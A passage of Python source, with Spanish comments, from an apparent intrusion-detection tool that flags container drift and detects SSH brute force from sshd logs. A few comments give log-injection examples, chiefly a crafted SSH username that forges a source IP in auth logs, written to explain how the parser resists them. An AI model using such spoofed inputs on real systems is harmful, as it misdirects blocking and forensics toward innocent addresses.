            moved.append({"pid": pid, "exe": exe, "box": hit["box"], "image": hit["image"], "start": start,
                          "parent": parent, "by": "namespace"})
    for key in set(_ns_seen) - alive:
        _ns_seen.pop(key, None)
    _moved[:] = moved[:64]
    return out


_moved: list[dict] = []
_ns_seen: dict = {}
_NS_KINDS = ("mnt", "pid", "net", "uts", "ipc", "cgroup")


_SUBREAPERS = re.compile(r"^(?:containerd-shim[\w-]*|conmon|runc|crun|youki|docker-containerd-shim|tini|catatonit)$")


def _adopted_parent(proc_root: str, parent) -> bool:
    """¿Su padre es quien adopta a los huérfanos (systemd, o el shim del runtime, que es subreaper)? Lo que sale de un
    contenedor con doble fork o setsid acaba ahí; lo que entra desde el host tiene por padre una sesión o un servicio."""
    if parent in (None, 0, 1):
        return parent == 1
    try:
        return bool(_SUBREAPERS.match(os.path.basename(os.readlink(f"{proc_root}/{parent}/exe"))))
    except OSError:
        return False


def _namespaces(proc_root: str, pid) -> list[str]:
    out = []
    for kind in _NS_KINDS:
        try:
            out.append(os.readlink(f"{proc_root}/{pid}/ns/{kind}"))
        except OSError:
            continue
    return out


def _container_namespaces(proc_root: str, pid_box: dict) -> dict:
    """{espacio de nombres: contenedor} de los espacios propios de cada contenedor (los que no son del host)."""
    host = set(_namespaces(proc_root, 1))
    out, done = {}, set()
    for pid, info in pid_box.items():
        cid = str(info["box"].get("id"))
        if cid in done:
            continue
        done.add(cid)
        for ns in _namespaces(proc_root, pid):
            if ns not in host:
                out.setdefault(ns, info)
    return out


def moved_out_of_containers(proc_root: str = "/proc") -> list[dict]:
    """Los procesos que salieron del cgroup de su contenedor (del último recorrido de container_processes)."""
    container_processes(proc_root)
    return list(_moved)


def _ns_pid(proc_root: str, name: str) -> int | None:
    """El pid del proceso dentro de su propio espacio de pids (último valor de NSpid)."""
    for line in textlines(_read_text(f"{proc_root}/{name}/status")):
        if line.startswith("NSpid:"):
            try:
                return int(line.split()[-1])
            except (ValueError, IndexError):
                return None
    return None


def _read_text(path: str) -> str:
    try:
        with open(path, encoding="utf-8", errors="replace", newline="\n") as fh:
            return fh.read(65536)
    except OSError:
        return ""


def _escalate_drift(sev: str, box: dict, volume: str | None = None) -> str:
    """0.1.2 · cobertura-red (revisión 0.1.2, 06-H3): un programa soltado en un contenedor privilegiado, con el socket del
    runtime o con el disco del host dentro es un paso del escape: crítico (con --enforce, el contenedor se congela).
    Revisión O3: lo que corre desde un volumen no sube (el workspace de un runner de CI)."""
    from arx.modules import ctrescape
    try:
        return ctrescape.escalate(sev, box, volume)
    except Exception:  # noqa: BLE001
        return sev


def _installed_inside(pids: list[int], exe: str) -> str | None:
    """El paquete del contenedor que trajo ese programa después de crearlo. Lo dice la base de paquetes de dentro, que
    puede escribir el root de dentro: sirve para explicarlo, no para bajar la gravedad."""
    from arx.modules import boxpkg
    for pid in pids[:4]:
        try:
            if name := boxpkg.package_of(pid, exe):
                return name
        except (OSError, ValueError):
            continue
    return None


def detect_container_drift(known=(), proc_root: str = "/proc", extra=None) -> list[dict]:
    """Hallazgos de drift. high; crit si corre desde un directorio temporal o es un minero conocido; info si lo lanzó
    un administrador desde fuera (docker exec, kubectl exec: su padre está fuera del contenedor). `extra`: lo que el
    hilo de exec vio al momento (execwatch.drain_containers), que puede haber terminado ya."""
    known = set(known or ())
    groups: dict[tuple, dict] = {}
    live = _drift_scan(proc_root)
    alive = {(d["pid"], d.get("start")) for d in live}
    for d in [*live, *(e for e in extra or () if (e.get("pid"), e.get("start")) not in alive)]:
        item = f"{d['image']}|{d['exe']}"
        if item in known:
            continue
        g = groups.setdefault((d["box"]["id"], d["exe"]), {**d, "pids": [], "ended": [], "item": item})
        g["volume"] = g.get("volume") or d.get("volume")
        (g["pids"] if (d["pid"], d.get("start")) in alive else g["ended"]).append(d["pid"])
        g["admin"] = g["admin"] and d["admin"]
        g["upper"] = g.get("upper") or d.get("upper")
    out = []
    for (_cid, exe), g in sorted(groups.items()):
        # desde un volumen sin más señales: med (un volumen de código en desarrollo, un runner de CI); desde /tmp (un
        # emptyDir, un tmpfs) o con nombre de minero: crit, venga de la capa o de un volumen
        sev = ("info" if g["admin"] else
               "crit" if exe.startswith(_DRIFT_TMP) or _MINER_NAMES.match(os.path.basename(exe)) else
               "med" if g.get("volume") else "high")
        box = g["box"]
        sev = _escalate_drift(sev, box, g.get("volume"))   # 0.1.2 · cobertura-red (06-H3, revisión O3)
        who = ", ".join(map(str, sorted(g["pids"]))) or tr("{v}, already ended", v=", ".join(map(str, g["ended"])))
        package = None if g["admin"] or g.get("volume") else _installed_inside(
            sorted(g["pids"]) or [d["pid"] for d in container_processes(proc_root) if d["box"]["id"] == g["box"]["id"]], exe)
        out.append({
            "sev": sev, "kind": "container_drift",
            "detail": tr("container {runtime} {cid} ran a program that was not in its image: {exe} (pid {v})",
                         runtime=box["runtime"], cid=box["id"][:12], exe=exe, v=who),
            "why": (tr("an administrator started it from outside the container (docker exec / kubectl exec)")
                    if g["admin"] else
                    tr("the package manager of the container says that it installed it, from its package {package}, after "
                       "the container was created. If this image does that when it starts, accept it once and it counts "
                       "for every container of the image; if not, someone is installing tools inside",
                       package=package) if package else
                    tr("it ran from a writable volume mounted into the container ({mount}): what is written there did "
                       "not come with the image", mount=g["volume"]) if g.get("volume") else
                    tr("the file changed after the container was created, and an image does not change: it was put there "
                       "afterwards") if g.get("how") == "date" else
                    tr("it is not the program that this image ran under that name the first time: its content is different")
                    if g.get("how") == "digest" else
                    tr("an image does not change: an executable that appears in the container's writable layer was "
                       "put there afterwards (a dropper, a miner, an attacker's tool)")),
            "target": {"exe": exe, "pids": sorted(g["pids"]), "container": box, "image": g["image"],
                       "cgroup": box.get("cgroup"), **({"upper": g["upper"]} if g.get("upper") else {}),
                       **({"volume": g["volume"]} if g.get("volume") else {}),
                       **({"ended": sorted(g["ended"])} if g["ended"] else {})},
            "set": "container_drift", "item": g["item"],
            "fp_key": f"container_drift|{box['id'][:12]}|{exe}"})
    return out


# ── auth.log / secure: fuerza bruta SSH + anti-forense (cierra GAP L2) ───────
AUTH_LOGS = ["/var/log/auth.log", "/var/log/secure"]  # Debian/Ubuntu · RHEL/Fedora
# sshd escribe el nombre de usuario que manda el cliente tal cual: `ssh "x from 192.0.2.1 port 1"@host` deja
# «Failed password for invalid user x from 192.0.2.1 port 1 from <su IP> port N ssh2». El origen de verdad es el ÚLTIMO
# «from <ip> port <n>», el que pone sshd al final (antes se tomaba el primero: el atacante elegía a qué IP se le
# atribuían los fallos, y con --enforce Arx bloqueaba la del administrador).
AUTH_FAIL_RE = re.compile(
    r"Failed password for (?:invalid user )?(.*) from ([0-9a-fA-F.:]+) port \d+(?: ssh2)?\s*$")
# `who` solo ve sesiones con terminal: un `ssh -T`, un `scp` o un túnel no aparecen en él. Un acceso aceptado es la
# línea ENTERA de sshd, anclada: «Invalid user Accepted publickey for root from 203.0.113.9 port 1 from …» (un nombre
# de usuario que manda cualquiera, sin cuenta) no es un acceso de root, ni para avisar ni para aprenderlo.
AUTH_OK_RE = re.compile(  # línea del journal (`-o cat`): el mensaje de sshd, desde el principio
    r"^Accepted [\w/@.-]+ for (\S+) from ([0-9a-fA-F.:]+) port \d+\b")
# Línea de auth.log: el mensaje empieza tras la PRIMERA etiqueta «sshd[pid]: » (fecha y host no llevan corchetes); lo
# que venga después es de sshd y puede llevar el usuario del cliente, también un «sshd[1]: Accepted …» de mentira
# (HZ#2 de Q). Del mensaje, las mismas expresiones ancladas que en el journal.
_FILE_SSHD_MSG = re.compile(r"^[^\[\]]*?\bsshd(?:-session|-auth)?\[\d+\]: (.*)$")


def _file_sshd_message(line: str) -> str | None:
    m = _FILE_SSHD_MSG.match(line)
    return m.group(1) if m else None
# W7 (0.1.0): en un servidor solo con llaves (lo recomendado) una fuerza bruta no deja «Failed password»: deja usuarios
# inválidos, cierres antes de autenticar y llaves rechazadas. Cada credencial probada y rechazada cuenta; cada conexión
# (ip, puerto) que acaba sin entrar cuenta una vez, aunque deje varias líneas (Invalid user → Failed → Connection
# closed). Siempre el ÚLTIMO «<ip> port <n>» de la línea, el que pone sshd (ver AUTH_FAIL_RE).
_IP = r"([0-9a-fA-F.:]+)"
AUTH_TRY_RE = re.compile(r"Failed (?:password|publickey|keyboard-interactive/pam|hostbased) for (?:invalid user )?"
                         r"(.*) from " + _IP + r" port (\d+) ssh2(?:: [A-Za-z0-9-]{1,40} SHA256:[A-Za-z0-9+/=]{1,64})?\s*$")
AUTH_PREAUTH_RES = (
    re.compile(r"^Invalid user (.*) from " + _IP + r" port (\d+)\s*$"),
    re.compile(r"^(?:Connection closed|Disconnected) (?:by|from) (?:authenticating|invalid) user (.*) " + _IP +
               r" port (\d+) \[preauth\]\s*$"),
    re.compile(r"^error: maximum authentication attempts exceeded for (?:invalid user )?(.*) from " + _IP +
               r" port (\d+) ssh2 \[preauth\]\s*$"),
)
AUTH_CONNS_MAX = 64     # conexiones recordadas por IP (para no contar dos veces la misma)
AUTH_WINDOW_S = 600     # 10 min de memoria
AUTH_THRESHOLD = 6      # fallos desde una misma IP dentro de la ventana
# B105 (en pruebas, 2026-12-13): los tres mayores atacantes de SSH del día probaban 2-3 contraseñas por conexión,
# una conexión cada 45-90 min, durante un día entero (85, 48 y 15 fallos; 17, 8 y 1 nombres de cuenta) y nunca llegaron
# a 6 fallos en 10 min: la ventana corta ve ráfagas, no paciencia. Esta memoria de 24 h por IP, en cubos de una hora,
# cuenta tres cosas que una persona que se equivoca no acumula: credenciales rechazadas, conexiones que acaban sin
# entrar y nombres de cuenta que NO EXISTEN aquí (quien prueba «admin», «oracle» y «test» no está escribiendo mal su
# contraseña). Cualquiera de las tres por encima de su umbral es fuerza bruta lenta: alta, y el bloqueo dura más que su
# cadencia (response.SLOW_TTL_MIN). Si desde esa dirección alguien entró de verdad, se avisa y no se bloquea sola.
SLOW_WINDOW_S = 24 * 3600
SLOW_FAILS = 20           # credenciales rechazadas en 24 h
SLOW_CONNS = 8            # conexiones que acabaron sin entrar en 24 h
SLOW_INVALID_USERS = 4    # nombres de cuenta inexistentes, distintos, en 24 h (3 compañeros con un error cada uno, no)
SLOW_REFIRE_S = 3600      # como mucho un aviso por IP y hora (si no se la pudo bloquear, sigue fallando)
# Memoria acotada. Se olvida primero lo que menos pesa (un fallo suelto), nunca por recencia: con 4.096 direcciones de
# un intento cada una, una botnet vaciaría la memoria del atacante paciente, y la marca de acceso del administrador
# (revisión de seguridad de 0.1.1.1). Lo que tiene acceso aceptado o ya avisó se conserva antes que nada.
SLOW_MAX_IPS = 4096
SLOW_NAMES_MAX = 8        # nombres de cuenta recordados por IP (el umbral de inexistentes es 3); 32 caracteres cada uno
SLOW_NAME_LEN = 32
_INVALID_USER_RE = re.compile(r"\binvalid user\b", re.I)
_KEY_FAIL_RE = re.compile(r"^Failed publickey\b")   # una llave rechazada: si esa conexión acaba entrando, no era un intento
AUTH_KEYFAILS_MAX = 64
KEY_LATE_S = 15   # el «Accepted» de esa misma conexión llega 1-2 s después: si cayó en el lote siguiente, se le espera UNA vez

# ── escaneo de puertos por conexiones (procfs) — GAP L1 ──────────────────────
SCAN_WINDOW_S = 600
SCAN_THRESHOLD = 8      # puertos locales distintos tocados por una misma IP
SCAN_PORTS_KEEP = 256   # los que se recuerdan de cada una: para contar hasta el umbral y decir cuáles, sobra


def _window_path(name: str):
    return config.state_dir() / f"sensor-window-{name}.json"


# Revisión 0.1.2, 04-B4: bajo una fuerza bruta las ventanas cambian en cada barrido y se reescribían (con fsync) en cada
# uno. En el servicio (`defer_window_writes`) viven en memoria y van a disco como mucho cada WINDOW_FLUSH_S; lo que
# un corte se lleve son, como mucho, esos segundos de cuenta (la fuerza bruta se sigue contando desde ahí). Se leen
# de memoria mientras el fichero siga siendo el que se dejó (otro proceso pudo tocarlo: entonces, del disco).
WINDOW_FLUSH_S = 60.0
_win_defer = [False]
_windows: dict[str, dict] = {}


def defer_window_writes(on: bool = True) -> None:
    _win_defer[0] = bool(on)


def _win_read(name: str, default=None):
    path = _window_path(name)
    hit = _windows.get(name)
    if _win_defer[0] and hit is not None and hit["path"] == str(path) and hit["sig"] == config._file_sig(path):
        return hit["data"]
    data = config.read_json(path, {} if default is None else default)
    if _win_defer[0]:
        _windows[name] = {"path": str(path), "data": data, "sig": config._file_sig(path), "flushed": float("-inf"),
                          "dirty": False}   # leída, no escrita: la primera escritura va a disco
    return data


def _win_write(name: str, data, force: bool = False) -> None:
    path = _window_path(name)
    if not _win_defer[0]:
        config.write_json(path, data, soft=True)
        return
    hit = _windows.get(name)
    now = time.monotonic()
    if not force and hit is not None and hit["path"] == str(path) and now - hit["flushed"] < WINDOW_FLUSH_S:
        hit.update(data=data, dirty=True)
        return
    config.write_json(path, data, soft=True)
    _windows[name] = {"path": str(path), "data": data, "sig": config._file_sig(path), "flushed": now,
                      "dirty": False}


def flush_windows() -> None:
    """Lo que esperaba en memoria, a disco (al parar el guardián, o cuando se quiera)."""
    for name, hit in list(_windows.items()):
        if hit.get("dirty"):
            _win_write(name, hit["data"], force=True)


def _prune(win: dict, now: float, ttl: int) -> dict:
    return {k: v for k, v in win.items() if now - v.get("t", 0) <= ttl}


# ── B105: memoria de 24 h por origen (fuerza bruta lenta) ─────────────────────
def _slow_hour(now: float) -> str:
    return str(int(now // 3600))


def _slow_prune(slow: dict, now: float) -> dict:
    """Lo de las últimas 24 h, por IP: cubos de una hora `h[hora] = [fallos, conexiones]`, nombres con su última vez.
    Una IP sin nada en 24 h se olvida; con más de SLOW_MAX_IPS, las que llevan más tiempo calladas."""
    floor = int(now // 3600) - 24
    out = {}
    for ip, s in (slow or {}).items():
        if not isinstance(s, dict) or now - float(s.get("t") or 0) > SLOW_WINDOW_S:
            continue
        s = dict(s)
        s["h"] = {k: v for k, v in (s.get("h") or {}).items() if str(k).isdigit() and int(k) > floor}
        s["users"] = {u: v for u, v in (s.get("users") or {}).items()
                      if isinstance(v, list) and len(v) == 2 and now - float(v[1] or 0) <= SLOW_WINDOW_S}
        s["invalid"] = {u: t for u, t in (s.get("invalid") or {}).items() if now - float(t or 0) <= SLOW_WINDOW_S}
        if s.get("k"):
            s["k"] = {p: v for p, v in s["k"].items() if isinstance(v, list) and len(v) == 3 and str(v[1]) in s["h"]}
            if not s["k"]:
                s.pop("k")
        if s.get("ok") and now - float(s["ok"]) > SLOW_WINDOW_S:
            s.pop("ok")
            s.pop("oku", None)
        if s["h"] or s.get("ok"):
            out[ip] = s
    if len(out) > SLOW_MAX_IPS:
        def weight(kv):
            s = kv[1]
            fails, conns, _span = _slow_totals(s)
            return (bool(s.get("ok") or s.get("fired")), fails + conns + len(s.get("invalid") or {}), float(s.get("t") or 0))
        out = dict(sorted(out.items(), key=weight)[-SLOW_MAX_IPS:])
    return out


SLOW_PORTS_MAX = 8   # M7: los últimos puertos de origen de cada dirección (lo que la caza reconoce como respuesta)


def _slow_note(slow: dict, ip: str, user: str, invalid: bool, now: float, new_conn: bool,
               key_port: str | None = None, src_port: str | None = None) -> None:
    """Una credencial rechazada más desde `ip` (y una conexión más si `new_conn`). `key_port`: era una llave rechazada
    de esa conexión; si acaba entrando, se descuenta."""
    s = slow.setdefault(ip, {"t": now, "h": {}, "users": {}, "invalid": {}})
    s["t"], s["new"], s["touched"] = now, True, True
    if src_port is not None and str(src_port).isdigit():
        sp = [p for p in (s.get("sp") or []) if p != int(src_port)] + [int(src_port)]
        s["sp"] = sp[-SLOW_PORTS_MAX:]
    hour = _slow_hour(now)
    cell = s.setdefault("h", {}).setdefault(hour, [0, 0])
    cell[0] += 1
    cell[1] += int(bool(new_conn))
    if key_port is not None:
        k = s.setdefault("k", {})
        prev = k.get(key_port) if isinstance(k.get(key_port), list) else [0, hour, 0]
        k[key_port] = [int(prev[0]) + 1, hour, int(prev[2]) or int(bool(new_conn))]
        while len(k) > AUTH_KEYFAILS_MAX:
            k.pop(next(iter(k)))
    user = str(user)[:SLOW_NAME_LEN]   # sshd ya recorta a 100; aquí lo justo para reconocerlo
    users = s.setdefault("users", {})
    if user in users:
        users[user] = [int(users[user][0]) + 1, now]
    elif len(users) < SLOW_NAMES_MAX:
        users[user] = [1, now]
    if invalid:
        names = s.setdefault("invalid", {})
        if user in names or len(names) < SLOW_NAMES_MAX:
            names[user] = now


def _discount_key_fails(win: dict, slow: dict, ip: str, port: str, now: float) -> None:
    """Esa conexión entró: las llaves que probó antes y sshd rechazó dejan de contar en las dos memorias."""
    e = win.get(ip)
    if isinstance(e, dict):
        n = int((e.get("keyfails") or {}).pop(port, 0) or 0)
        if n:
            e["fails"] = max(0, int(e.get("fails") or 0) - n)
    s = slow.get(ip)
    if isinstance(s, dict) and isinstance(s.get("k"), dict) and port in s["k"]:
        n, hour, counted_conn = s["k"].pop(port)
        cell = (s.get("h") or {}).get(str(hour))
        if isinstance(cell, list) and len(cell) == 2:
            cell[0] = max(0, int(cell[0]) - int(n))
            cell[1] = max(0, int(cell[1]) - int(counted_conn))
        s["touched"] = True


def _slow_totals(s: dict) -> tuple[int, int, float]:
    """(fallos, conexiones, horas que abarca) de lo que esta IP acumula en su memoria."""
    cells = list((s.get("h") or {}).values())
    fails = sum(int(c[0]) for c in cells if isinstance(c, list) and c)
    conns = sum(int(c[1]) for c in cells if isinstance(c, list) and len(c) > 1)
    hours = sorted(int(k) for k in (s.get("h") or {}) if str(k).isdigit())
    span = (hours[-1] - hours[0] + 1) if hours else 0
    return fails, conns, float(span)


def _slow_reasons(s: dict) -> list[str]:
    fails, conns, _span = _slow_totals(s)
    out = []
    if fails >= SLOW_FAILS:
        out.append(tr("{n} rejected credentials in 24 h", n=fails))
    if conns >= SLOW_CONNS:
        out.append(tr("{n} connections that ended without logging in", n=conns))
    if len(s.get("invalid") or {}) >= SLOW_INVALID_USERS:
        out.append(tr("{n} account names that do not exist here", n=len(s["invalid"])))
    return out


def user_label(user) -> str:
    """El usuario más probado, para un texto: «(vacío)» si el atacante mandó un nombre vacío (salía «usuario más
    probado: », H20 del campo rc3)."""
    u = str(user if user is not None else "")
    return u if u.strip() else tr("(empty)")


def _slow_finding(ip: str, s: dict, reasons: list[str], now: float) -> dict:
    fails, conns, span = _slow_totals(s)
    users = s.get("users") or {}
    user = max(users, key=lambda u: int(users[u][0])) if users else "?"   # el más probado, no el último
    known = bool(s.get("ok"))
    return {
        "sev": "high", "kind": "auth_bruteforce",
        "detail": tr("slow brute force from {ip}: {fails} rejected credentials in {conns} connections over {hours} h "
                     "({reasons}; most tried user: {user})", ip=ip, fails=fails, conns=conns, hours=int(span),
                     reasons="; ".join(reasons), user=user_label(user)),
        "fp_key": f"auth_bruteforce|lenta|{ip}",
        "why": tr("an attacker that spreads its attempts over the day: far too many rejected credentials, connections "
                  "without a login or invented account names in 24 hours for anyone who is not guessing · if this address "
                  "is yours: arx unblock {ip}", ip=ip)
        + (tr(" · someone logged in from this address in the last 24 h") if known else ""),
        "target": {"ip": ip, "user": user, "slow": True, "fails": fails, "conns": conns, "hours": int(span),
                   "users": sorted(users)[:SLOW_NAMES_MAX], "invalid_users": sorted(s.get("invalid") or {})[:8],
                   **_known_of(s)},
    }


def _known_of(s: dict | None) -> dict:
    """A1: si desde esa dirección se entró en 24 h (con llave, o un acceso que la base sellada conoce) y con qué
    cuentas entró con llave."""
    if not isinstance(s, dict) or not s.get("ok"):
        return {}
    return {"known": True, **({"key_users": list(s["oku"])} if s.get("oku") else {})}


# ── H21: fuerza bruta repartida por debajo del umbral ────────────────────────────
# Campo de rc3 (señuelo, 19-dic): 1.445 contraseñas fallidas de 560 direcciones; 616 de ellas, de 554 direcciones con 7
# fallos como mucho cada una, sin un solo aviso: ni la ventana de 10 min ni la memoria de 24 h por dirección ven una
# campaña que se reparte. Se mira el conjunto, en la misma memoria de 24 h (las credenciales rechazadas las escribe sshd
# tras una conexión TCP completa: no se falsifican): con al menos CAMPAIGN_MIN_IPS direcciones por debajo de todos los
# umbrales y nombres de cuenta que prueban a la vez al menos CAMPAIGN_SHARED_IPS de ellas, es una campaña. Se avisa una
# vez al día (cuántas direcciones, qué cuentas prueban a la vez y desde qué redes), y mientras dure baja el umbral por
# dirección, solo con criterio verificado: una dirección que ya sumó CAMPAIGN_IP_FAILS credenciales rechazadas, probó
# al menos un nombre que aquí no existe Y se comporta como la campaña (un nombre de la campaña que no existe, o dos de
# sus nombres) se bloquea como un origen lento. Quien falla con su propia cuenta, o con cuentas que existen, no; quien
# entró desde ahí con llave o la base sellada conoce, tampoco (response.known_origin_rule). Sus redes, si llegan a tres
# direcciones bloqueadas, caen enteras por la regla de siempre (response._net_offender). Lo que sale de un fichero de
# syslog (sin journald) se bloquea igual, pero no como verificado (M3).
CAMPAIGN_MIN_IPS = 20
CAMPAIGN_SHARED_IPS = 5
CAMPAIGN_IP_FAILS = 3
CAMPAIGN_EVERY_S = 60.0     # el conjunto se recalcula como mucho cada minuto (con 4.096 direcciones, unos ms)
CAMPAIGN_NAMES_SHOWN = 6
_campaign: dict = {"at": float("-inf"), "state": None}


def _blocked_now():
    """R1: ¿está bloqueada esta dirección ahora (un /32 vigente o su red)? Se lee el registro de Arx una sola vez por
    lectura del log, y solo si hace falta."""
    memo: dict = {}

    def check(ip: str) -> bool:
        if "blocks" not in memo:
            try:
                from arx.modules import response
                memo["blocks"] = list(response._load_blocks())
                memo["now"] = response._now()
            except Exception:  # noqa: BLE001 - sin saberlo, se da por no bloqueada: lo lento la sigue mirando
                memo["blocks"], memo["now"] = [], None
        try:
            a = ipaddress.ip_address(ip)
        except ValueError:
            return False
        for b in memo["blocks"]:
            rv = b.get("revert") if isinstance(b, dict) and isinstance(b.get("revert"), dict) else {}
            exp = b.get("expires_at")
            if exp and memo["now"] is not None and str(exp) <= memo["now"].isoformat(timespec="seconds"):
                continue
            if rv.get("tool") in ("nft_ip", "ufw_ip") and str(rv.get("ip")) == str(a):
                return True
            if rv.get("tool") == "nft_net":
                try:
                    if a in ipaddress.ip_network(str(rv.get("net"))):
                        return True
                except ValueError:
                    continue
        return False
    return check


def source_ports(ips) -> dict[str, set[int]]:
    """M7: los puertos de origen con los que cada una de estas direcciones habló con sshd en las últimas 24 h."""
    slow = _win_read("auth_slow", {}) or {}
    out: dict[str, set[int]] = {}
    for ip in ips:
        s = slow.get(ip) if isinstance(slow, dict) else None
        ports = {p for p in (s.get("sp") or []) if isinstance(p, int)} if isinstance(s, dict) else set()
        if ports:
            out[ip] = ports
    return out


def _campaign_state(slow: dict, win: dict, own: set, now: float) -> dict | None:
    """La campaña de las últimas 24 h, o None: {"ips": direcciones por debajo del umbral, "fails", "names": {nombre:
    direcciones}, "common": nombres de la campaña, "nets": {red: direcciones}}."""
    below, fails, names, nets = 0, 0, {}, {}
    for ip, s in slow.items():
        if not isinstance(s, dict) or s.get("ok") or ip in own:
            continue
        f, _conns, _span = _slow_totals(s)
        if f <= 0 or _slow_reasons(s) or (win.get(ip) or {}).get("fired"):
            continue
        below += 1
        fails += f
        for name in set(s.get("users") or {}) | set(s.get("invalid") or {}):
            names[name] = names.get(name, 0) + 1
        try:
            a = ipaddress.ip_address(ip)
            if a.is_global:
                net = str(ipaddress.ip_network(f"{a}/{24 if a.version == 4 else 64}", strict=False))
                nets[net] = nets.get(net, 0) + 1
        except ValueError:
            pass
    common = {n for n, k in names.items() if k >= CAMPAIGN_SHARED_IPS}
    if below < CAMPAIGN_MIN_IPS or not common:
        return None
    return {"ips": below, "fails": fails, "names": {n: names[n] for n in common}, "common": common, "nets": nets}


def _campaign_member(s: dict, common: set) -> bool:
    """¿Esta dirección se comporta como la campaña, con prueba suficiente para bloquearla? Siempre con al menos un nombre
    de cuenta que aquí no existe (B5: quien administra y falla con root y luego con ubuntu no es la campaña)."""
    fails, _conns, _span = _slow_totals(s)
    invalid = set(s.get("invalid") or {})
    if fails < CAMPAIGN_IP_FAILS or s.get("ok") or not invalid:
        return False
    tried = set(s.get("users") or {}) | invalid
    return bool(invalid & common) or len(tried & common) >= 2


def campaign_findings(slow: dict, win: dict, batch_ips: list, now: float, own: set | None = None) -> list[dict]:
    """El aviso de la campaña (uno al día) y el bloqueo de las direcciones de este lote que se comportan como ella."""
    own = own if own is not None else _own_addresses()
    if now - _campaign["at"] >= CAMPAIGN_EVERY_S or _campaign["at"] > now:
        _campaign["state"], _campaign["at"] = _campaign_state(slow, win, own, now), now
    st = _campaign["state"]
    if not st:
        return []
    out = []
    shown = sorted(st["names"], key=lambda n: (-st["names"][n], n))[:CAMPAIGN_NAMES_SHOWN]
    top = sorted((n for n, k in st["nets"].items() if k >= 2), key=lambda n: (-st["nets"][n], n))[:4]
    day = time.strftime("%Y-%m-%d", time.gmtime(now))
    if _campaign.get("told") != day:   # el aviso, una vez al día (su huella también es del día)
        _campaign["told"] = day
        out.append({
            "sev": "med", "kind": "ssh_campaign",
            "detail": tr("distributed SSH brute force: {n} addresses with {fails} rejected credentials in 24 h, each "
                         "below the per-address threshold (accounts tried from many addresses: {users}{nets})",
                         n=st["ips"], fails=st["fails"], users=", ".join(shown),
                         nets=tr("; networks with most addresses: {nets}",
                                 nets=", ".join(f"{n} ({st['nets'][n]})" for n in top)) if top else ""),
            "why": tr("one campaign spread over many addresses so that none reaches the threshold; Arx blocks each "
                      "address that keeps failing like the campaign, and the networks it comes from · with SSH keys "
                      "only, a campaign like this cannot work:  arx proposals"),
            "target": {"ips": st["ips"], "fails": st["fails"], "users": shown, "nets": top},
            "fp_key": f"ssh_campaign|{day}",
        })
    for ip in batch_ips:
        s = slow.get(ip)
        if not isinstance(s, dict) or ip in own or (win.get(ip) or {}).get("fired") or _slow_reasons(s):
            continue   # lo de su umbral ya lo avisa la ráfaga o lo lento
        if s.get("fired") and 0 <= now - float(s["fired"]) < SLOW_REFIRE_S:   # C2-3: la pared atrás no lo calla
            continue
        if not _campaign_member(s, st["common"]):
            continue
        s["fired"], s["touched"] = now, True
        f = _slow_finding(ip, s, [tr("part of a distributed campaign of {n} addresses", n=st["ips"])], now)
        f["target"]["campaign"] = True
        f["fp_key"] = f"auth_bruteforce|campaña|{ip}"
        out.append(f)
    return out


def login_finding(item: str, access: dict | None = None) -> dict:
    """Un acceso `cuenta@origen` que la base no conoce (mismo hallazgo venga de donde venga).

    `access` es lo que dijo el log de ese acceso (`parse_accepted`; `{}` si la línea casó con «Accepted» pero no se
    pudo entender). Sin él (`who`) no se sabe cómo entró. El sensor nunca rebaja: la severidad la decide el guardián
    con la base sellada (`guard._rate_login`)."""
    f = {"sev": "high", "kind": "login_users", "detail": tr("new in login_users: {item}", item=item),
         "why": tr("access from an account or origin the baseline does not know"),
         "target": {"user": item}, "set": "login_users", "item": item,
         "fp_key": f"login_users|nuevo en login_users: {item}"}
    if access is not None:
        f["access"] = access
    return f


# ── M4: quién entró y con qué clave ──────────────────────────────────────────
# `Accepted <método> for <cuenta> from <ip> port <n> ssh2[: <TIPO> SHA256:<huella>[ ID <id> (serial <n>) CA <TIPO>
# SHA256:<huella de la CA>]]`. OpenSSH 9.x lo escribe desde `sshd`, OpenSSH 10 desde `sshd-session`; el journal
# (`-o cat`) no lleva prefijo. Se ancla la línea ENTERA: lo que sobra por delante o por detrás no es de sshd.
_SSHD_TAG = r"(?:.*?\bsshd(?:-session|-auth)?\[\d+\]: )?"
_FP = r"SHA256:[A-Za-z0-9+/]+=*"
ACCEPTED_RE = re.compile(
    rf"^{_SSHD_TAG}Accepted (?P<method>[\w@.-]+)(?:/\w+)? for (?P<user>\S+) from (?P<origin>[0-9a-fA-F.:]+) "
    rf"port (?P<port>\d+) ssh2"
    rf"(?:: (?P<ktype>[\w@.-]+) (?P<fp>{_FP})"
    rf"(?: ID (?P<cid>.*) \(serial (?P<serial>\d+)\) CA (?P<catype>[\w@.-]+) (?P<cafp>{_FP}))?)?\s*$")
CERT_ID_MAX = 64


def parse_accepted(line: str) -> dict | None:
    """El acceso que describe una línea `Accepted …` de sshd, o None si no es una de verdad entera.

    Una clave sin huella legible, una línea recortada, un «Invalid user …» o texto delante que no sea la etiqueta de
    sshd no casan: no crean ninguna identidad. El ID de un certificado lo escribe quien lo firmó y puede imitar lo
    que sigue (` (serial 0) CA … SHA256:…`): el ID es lo ancho y la CA real, siempre, lo último de la línea."""
    m = ACCEPTED_RE.match(line.rstrip("\r\n"))
    if not m:
        return None
    method, ktype, fp = m.group("method"), m.group("ktype"), m.group("fp")
    if method == "publickey" and not fp:
        return None  # sin huella no hay identidad que reconocer (y tampoco una línea de sshd que entendamos)
    cert = None
    if m.group("cafp"):
        cert = {"id": redact.printable(m.group("cid"))[:CERT_ID_MAX], "serial": int(m.group("serial")),
                "ca_type": m.group("catype"), "ca_fingerprint": m.group("cafp")}
    return {"user": m.group("user"), "origin": m.group("origin"), "port": int(m.group("port")), "method": method,
            "key_type": ktype, "fingerprint": fp, "cert": cert}


def access_severity(access: dict, known_keys, known_cas) -> str:
    """Severidad de un acceso desde un ORIGEN NUEVO. Solo una clave (o un certificado de una CA) que el
    `authorized_keys` sellado de esa cuenta ya autoriza lo deja en `low`: es lo normal de un administrador. Todo lo
    demás —una clave que nadie aprobó, una contraseña, el teclado, una línea sin huella— es `high`."""
    if not access or access.get("method") != "publickey" or not access.get("fingerprint"):
        return "high"
    cert = access.get("cert")
    if cert:
        return "low" if cert.get("ca_fingerprint") in known_cas else "high"
    return "low" if access["fingerprint"] in known_keys else "high"


def known_login_finding(item: str, access: dict | None, note: dict | None = None,
                        device: str | None = None) -> dict:
    """El acceso de origen nuevo con una clave (o una CA) que el sellado ya autoriza: se registra y entra en el
    resumen, sin Tier 2 ni alerta. Es un tipo propio (`login_known`): nada de lo que actúa sobre un `login_users`
    —bloquear, preguntar al modelo, marcar los procesos de esa cuenta— lo ve. Mantiene `set`/`item` para que una
